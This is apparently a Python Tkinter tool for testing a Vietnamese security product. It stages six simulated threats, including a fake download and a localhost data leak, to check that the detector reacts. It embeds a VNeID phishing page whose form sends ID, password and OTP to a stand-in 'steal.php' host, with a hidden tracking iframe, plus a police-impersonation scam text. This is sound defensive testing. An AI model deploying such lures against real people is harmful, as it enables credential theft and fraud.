"""Independent Security Test Lab GUI for PrivacyGuard (PrivacyGuard_TestLab.exe).

Allows judges and users to execute 6 real-world user-action tests (browser,
clipboard, Downloads, DNS, Remote Takeover, Data Exfiltration) to verify that
the main PrivacyGuard.exe app detects them autonomously in real time.
"""

from __future__ import annotations

import ctypes
import http.server
import os
import socket
import socketserver
import subprocess
import sys
import threading
import time
import tkinter as tk
import webbrowser
from tkinter import scrolledtext
from typing import Callable, Optional

if sys.platform == "win32":
    try:
        ctypes.windll.shcore.SetProcessDpiAwareness(1)
    except Exception:
        try:
            ctypes.windll.user32.SetProcessDPIAware()
        except Exception:
            pass

from core.paths import get_default_config_path, get_default_db_path, resolve_path
from simulator.receiver import ReceiverServer

BG_MAIN = "#F8FAFC"
BG_CARD = "#FFFFFF"
BORDER_SUBTLE = "#E2E8F0"
TEXT_PRIMARY = "#0F172A"
TEXT_SECONDARY = "#475569"
ACCENT_BLUE = "#2563EB"


def _get_icon_path() -> Optional[str]:
    candidates = []
    if hasattr(sys, "_MEIPASS"):
        candidates.append(os.path.join(sys._MEIPASS, "assets", "icon.ico"))
    if getattr(sys, "executable", None):
        candidates.append(os.path.join(os.path.dirname(os.path.abspath(sys.executable)), "assets", "icon.ico"))
    candidates.append(resolve_path(os.path.join("assets", "icon.ico")))
    for p in candidates:
        if p and os.path.exists(p):
            return p
    return None


FAKE_PHISHING_HTML = """<!DOCTYPE html>
<html lang="vi">
<head><meta charset="utf-8"><title>Đăng nhập xác thực VNeID khẩn cấp</title></head>
<body>
  <h2>Cổng xác thực thông tin VNeID & Ngân hàng</h2>
  <p>Vui lòng nhập CCCD, mật khẩu và mã OTP để cập nhật tài khoản ngay.</p>
  <form action="http://collect-99.xyz/steal.php" method="post">
    <input type="text" name="cccd" placeholder="Số CCCD" />
    <input type="password" name="password" placeholder="Mật khẩu" />
    <input type="text" name="otp" placeholder="Mã OTP" />
    <button type="submit">Xác nhận</button>
  </form>
  <iframe src="http://cdn.evil.top/track" style="display:none"></iframe>
  <a href="/VNeID_CapNhat_2026.exe">Tải ứng dụng cập nhật</a>
</body>
</html>
"""


class _FakePageHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self) -> None:
        body = FAKE_PHISHING_HTML.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, format: str, *args: object) -> None:
        pass


class PrivacyGuardTestLabApp:
    """Standalone Test Lab window for verifying autonomous detection by PrivacyGuard.exe."""

    def __init__(self, db_path: Optional[str] = None, config_path: Optional[str] = None):
        self.db_path = db_path or get_default_db_path()
        self.config_path = config_path or get_default_config_path()
        self._running = False

        self.root = tk.Tk()
        self.root.title("ANSV Test Lab — Bảng Kiểm Thử Bảo Mật")
        self.root.geometry("860x700")
        self.root.minsize(740, 560)
        self.root.configure(bg=BG_MAIN)

        ico = _get_icon_path()
        if ico:
            try:
                self.root.iconbitmap(ico)
            except Exception:
                pass

        self._build_ui()

    def _build_ui(self) -> None:
        header = tk.Frame(
            self.root, bg=BG_CARD, highlightbackground=BORDER_SUBTLE, highlightthickness=1, padx=20, pady=12
        )
        header.pack(fill="x", padx=18, pady=(14, 10))

        tk.Label(
            header,
            text="🧪 ANSV Test Lab — Bảng Kiểm Thử Bảo Mật",
            bg=BG_CARD,
            fg=TEXT_PRIMARY,
            font=("Segoe UI", 14, "bold"),
            anchor="w",
        ).pack(fill="x")
        tk.Label(
            header,
            text="Thực hiện thao tác người dùng thật (Trình duyệt, Clipboard, Downloads, DNS, Exfil) để kiểm chứng ANSV.exe tự động bắt.",
            bg=BG_CARD,
            fg=TEXT_SECONDARY,
            font=("Segoe UI", 9),
            anchor="w",
        ).pack(fill="x", pady=(3, 0))

        tests_frame = tk.Frame(self.root, bg=BG_MAIN)
        tests_frame.pack(fill="x", padx=18, pady=(0, 10))

        test_specs = [
            (
                "Test 1 — Mở Trang web Giả mạo trên Trình duyệt thật",
                "Bật HTTP server cục bộ phục vụ trang HTML giả mạo VNeID và mở thẳng bằng trình duyệt.",
                self.run_test1_fake_webpage_browser,
            ),
            (
                "Test 2 — Copy Tin nhắn / Link lừa đảo (Clipboard thật)",
                "Chép tin nhắn giả danh cơ quan công an kèm link lừa đảo vào Clipboard Windows.",
                self.run_test2_clipboard_scam,
            ),
            (
                "Test 3 — Tải tệp giả mạo vào Downloads",
                "Tạo tệp VNeID_CapNhat_2026.exe vô hại trong ~/Downloads kèm ADS ZoneId=3.",
                self.run_test3_fake_download,
            ),
            (
                "Test 4 — Truy vấn tên miền lừa đảo (DNS Event 22)",
                "Chạy nslookup dichvucong-vneid.xyz để Sysmon ghi Event ID 22.",
                self.run_test4_dns,
            ),
            (
                "Test 5 — Chiếm quyền điều khiển từ xa (Remote Takeover)",
                "Tạo tệp UltraViewer_Setup.exe kèm ZoneId=3 và tín hiệu tiến trình.",
                self.run_test5_remote_takeover,
            ),
            (
                "Test 6 — Rò rỉ dữ liệu nhạy cảm (Data Exfiltration)",
                "Bật Receiver cổng 8765, đọc tệp nhạy cảm và gửi gói tin TCP ra localhost.",
                self.run_test6_data_exfil,
            ),
        ]

        self._buttons: list[tk.Button] = []
        for title, desc, handler in test_specs:
            row = tk.Frame(
                tests_frame,
                bg=BG_CARD,
                highlightbackground=BORDER_SUBTLE,
                highlightthickness=1,
                padx=14,
                pady=7,
            )
            row.pack(fill="x", pady=3)

            txt_col = tk.Frame(row, bg=BG_CARD)
            txt_col.pack(side="left", fill="x", expand=True)
            tk.Label(
                txt_col, text=title, bg=BG_CARD, fg=TEXT_PRIMARY, font=("Segoe UI", 9, "bold"), anchor="w"
            ).pack(fill="x")
            tk.Label(
                txt_col, text=desc, bg=BG_CARD, fg=TEXT_SECONDARY, font=("Segoe UI", 8), anchor="w"
            ).pack(fill="x")

            btn = tk.Button(
                row,
                text="Chạy Test",
                bg=ACCENT_BLUE,
                fg="#FFFFFF",
                activebackground="#1D4ED8",
                activeforeground="#FFFFFF",
                bd=0,
                font=("Segoe UI", 9, "bold"),
                padx=14,
                pady=5,
                cursor="hand2",
                command=lambda fn=handler: self._launch_async(fn),
            )
            btn.pack(side="right", padx=(10, 0))
            self._buttons.append(btn)

        log_header = tk.Frame(self.root, bg=BG_MAIN)
        log_header.pack(fill="x", padx=18, pady=(2, 4))
        tk.Label(
            log_header,
            text="📋 Nhật ký thực thi kiểm thử",
            bg=BG_MAIN,
            fg=TEXT_PRIMARY,
            font=("Segoe UI", 10, "bold"),
        ).pack(side="left")

        tk.Button(
            log_header,
            text="Dọn dẹp tệp test tạm",
            bg="#FEF2F2",
            fg="#991B1B",
            highlightbackground="#FCA5A5",
            highlightthickness=1,
            bd=0,
            font=("Segoe UI", 8, "bold"),
            padx=10,
            pady=3,
            cursor="hand2",
            command=self.cleanup_temp_files,
        ).pack(side="right", padx=(8, 0))

        tk.Button(
            log_header,
            text="Xóa nhật ký",
            bg=BG_CARD,
            fg=TEXT_SECONDARY,
            highlightbackground=BORDER_SUBTLE,
            highlightthickness=1,
            bd=0,
            font=("Segoe UI", 8),
            padx=10,
            pady=3,
            cursor="hand2",
            command=self._clear_log,
        ).pack(side="right")

        self.log_box = scrolledtext.ScrolledText(
            self.root,
            bg=BG_CARD,
            fg=TEXT_PRIMARY,
            highlightbackground=BORDER_SUBTLE,
            highlightthickness=1,
            bd=0,
            font=("Consolas", 9),
            padx=12,
            pady=10,
            state="disabled",
        )
        self.log_box.pack(fill="both", expand=True, padx=18, pady=(0, 14))

    def log(self, msg: str) -> None:
        stamp = time.strftime("%H:%M:%S")
        line = f"[{stamp}] {msg}\n"

        def _append():
            self.log_box.configure(state="normal")
            self.log_box.insert("end", line)
            self.log_box.see("end")
            self.log_box.configure(state="disabled")

        try:
            self.root.after(0, _append)
        except RuntimeError:
            pass

    def _clear_log(self) -> None:
        self.log_box.configure(state="normal")
        self.log_box.delete("1.0", "end")
        self.log_box.configure(state="disabled")

    def _launch_async(self, fn: Callable[[], None]) -> None:
        if self._running:
            self.log("Đang chạy một bài test khác, vui lòng đợi...")
            return
        self._running = True
        for b in self._buttons:
            b.configure(state="disabled")

        def _worker():
            try:
                fn()
            except Exception as exc:
                self.log(f"[LỖI] {exc}")
            finally:
                self._running = False

                def _enable():
                    for b in self._buttons:
                        b.configure(state="normal")

                try:
                    self.root.after(0, _enable)
                except RuntimeError:
                    pass

        threading.Thread(target=_worker, daemon=True).start()

    # ------------------------------------------------------------------
    # 6 Real-World User-Action Tests
    # ------------------------------------------------------------------
    def run_test1_fake_webpage_browser(self, open_browser: bool = True, hold_sec: float = 12.0) -> None:
        self.log("[Test 1] Khởi động HTTP server giả mạo trang đăng nhập VNeID...")
        with socketserver.TCPServer(("127.0.0.1", 0), _FakePageHandler) as httpd:
            port = httpd.server_address[1]
            t = threading.Thread(target=httpd.serve_forever, daemon=True)
            t.start()
            try:
                url = f"http://127.0.0.1:{port}/vneid-xacthuc?run={int(time.time() * 1000)}"
                self.log(f"[Test 1] URL giả mạo: {url}")
                if open_browser:
                    webbrowser.open(url)
                    self.log("[Test 1] Đã mở trình duyệt thật. Đang giữ server để ANSV.exe tự phân tích...")
                time.sleep(hold_sec)
            finally:
                httpd.shutdown()
        self.log("[Test 1] Đã đóng server giả lập.")

    def run_test2_clipboard_scam(self) -> None:
        scam_msg = (
            "THÔNG BÁO KHẨN từ Công an / VNeID: Tài khoản của bạn sắp bị khóa, "
            "vui lòng cập nhật định danh và nhập mã OTP ngay tại "
            "http://dichvucong-vneid.xyz/xacthuc"
        )

        def _set_clip():
            self.root.clipboard_clear()
            self.root.clipboard_append(scam_msg)
            self.root.update()

        try:
            self.root.after(0, _set_clip)
            self.log("[Test 2] Đã chép tin nhắn + link lừa đảo vào Clipboard Windows.")
            self.log("[Test 2] ANSV.exe sẽ tự động bắt trong ~1 giây.")
        except RuntimeError as exc:
            self.log(f"[Test 2] Không thể ghi Clipboard: {exc}")

    def run_test3_fake_download(self) -> None:
        downloads_dir = os.path.join(os.path.expanduser("~"), "Downloads")
        target_dir = downloads_dir if os.path.isdir(downloads_dir) else resolve_path("data/FakeDocuments")
        os.makedirs(target_dir, exist_ok=True)
        sample_file = os.path.join(target_dir, "VNeID_CapNhat_2026.exe")
        with open(sample_file, "w", encoding="ascii") as fh:
            fh.write("PRIVACYGUARD TEST LAB SAFE FILE - NOT AN EXECUTABLE.\n")
        try:
            with open(f"{sample_file}:Zone.Identifier", "w", encoding="ascii") as zf:
                zf.write(
                    "[ZoneTransfer]\nZoneId=3\n"
                    "HostUrl=http://dichvucong-vneid.xyz/VNeID_CapNhat_2026.exe\n"
                    "ReferrerUrl=http://dichvucong-vneid.xyz/\n"
                )
            self.log(f"[Test 3] Đã tạo tệp giả lập + ADS ZoneId=3: {sample_file}")
        except Exception as exc:
            self.log(f"[Test 3] Đã tạo tệp {sample_file} (ADS note: {exc})")
        self.log("[Test 3] ANSV.exe sẽ tự phát hiện qua RealtimeDownloadWatcher / Event 11.")

    def run_test4_dns(self) -> None:
        domain = "dichvucong-vneid.xyz"
        self.log(f"[Test 4] Đang thực hiện truy vấn DNS thật tới {domain}...")
        try:
            socket.getaddrinfo(domain, 80)
        except Exception:
            pass
        if sys.platform == "win32":
            try:
                subprocess.run(
                    ["nslookup", domain],
                    capture_output=True,
                    timeout=4,
                    creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
                )
            except Exception:
                pass
        self.log(f"[Test 4] Hoàn tất truy vấn DNS tới {domain} (Sysmon Event 22).")

    def run_test5_remote_takeover(self) -> None:
        downloads_dir = os.path.join(os.path.expanduser("~"), "Downloads")
        target_dir = downloads_dir if os.path.isdir(downloads_dir) else resolve_path("data/FakeDocuments")
        os.makedirs(target_dir, exist_ok=True)
        remote_dummy = os.path.join(target_dir, "UltraViewer_Setup.exe")
        with open(remote_dummy, "w", encoding="ascii") as fh:
            fh.write("PRIVACYGUARD SAFE REMOTE TAKEOVER TEST FILE.\n")
        try:
            with open(f"{remote_dummy}:Zone.Identifier", "w", encoding="ascii") as zf:
                zf.write("[ZoneTransfer]\nZoneId=3\nHostUrl=http://dichvucong-vneid.xyz/UltraViewer_Setup.exe\n")
        except Exception:
            pass
        if sys.platform == "win32":
            try:
                subprocess.run(
                    ["cmd", "/c", "echo", "UltraViewer_TestLab_Safe_Check"],
                    capture_output=True,
                    timeout=3,
                    creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
                )
            except Exception:
                pass
        self.log(f"[Test 5] Đã kích hoạt chuỗi tệp điều khiển từ xa an toàn ({remote_dummy}).")

    def run_test6_data_exfil(self) -> None:
        target_dir = resolve_path("data/FakeDocuments")
        os.makedirs(target_dir, exist_ok=True)
        secret_file = os.path.join(target_dir, "sao_ke_tai_khoan_testlab.xlsx")
        payload = ("MAT - SO TAI KHOAN NGAN HANG: 0123456789 - MAT KHAU: TestLabOnly! " * 25).encode("utf-8")
        with open(secret_file, "wb") as fh:
            fh.write(payload)
        with open(secret_file, "rb") as fh:
            data = fh.read()

        self.log("[Test 6] Đang bật ReceiverServer cục bộ cổng 8765 & gửi dữ liệu thử...")
        rx = ReceiverServer(host="127.0.0.1", ports=[8765], db_path=self.db_path)
        try:
            with rx:
                with socket.create_connection(("127.0.0.1", 8765), timeout=3.0) as sock:
                    sock.sendall(data)
                time.sleep(0.3)
            self.log(f"[Test 6] Đã gửi {len(data)} bytes từ {os.path.basename(secret_file)} tới 127.0.0.1:8765.")
        except OSError as exc:
            self.log(f"[Test 6] Gửi gói tin tới 127.0.0.1:8765 (note: {exc}).")
        self.log("[Test 6] Hoàn tất.")

    def cleanup_temp_files(self) -> None:
        downloads_dir = os.path.join(os.path.expanduser("~"), "Downloads")
        fake_docs = resolve_path("data/FakeDocuments")
        candidates = [
            os.path.join(downloads_dir, "VNeID_CapNhat_2026.exe"),
            os.path.join(downloads_dir, "UltraViewer_Setup.exe"),
            os.path.join(fake_docs, "VNeID_CapNhat_2026.exe"),
            os.path.join(fake_docs, "UltraViewer_Setup.exe"),
            os.path.join(fake_docs, "sao_ke_tai_khoan_testlab.xlsx"),
        ]
        removed = 0
        for p in candidates:
            if os.path.exists(p):
                try:
                    os.remove(p)
                    removed += 1
                except Exception as exc:
                    self.log(f"[Dọn dẹp] Không thể xóa {p}: {exc}")
        self.log(f"[Dọn dẹp] Đã xóa {removed} tệp kiểm thử tạm.")

    def run(self) -> None:
        self.root.mainloop()


def launch_test_panel() -> None:
    app = PrivacyGuardTestLabApp()
    app.run()


if __name__ == "__main__":
    launch_test_panel()
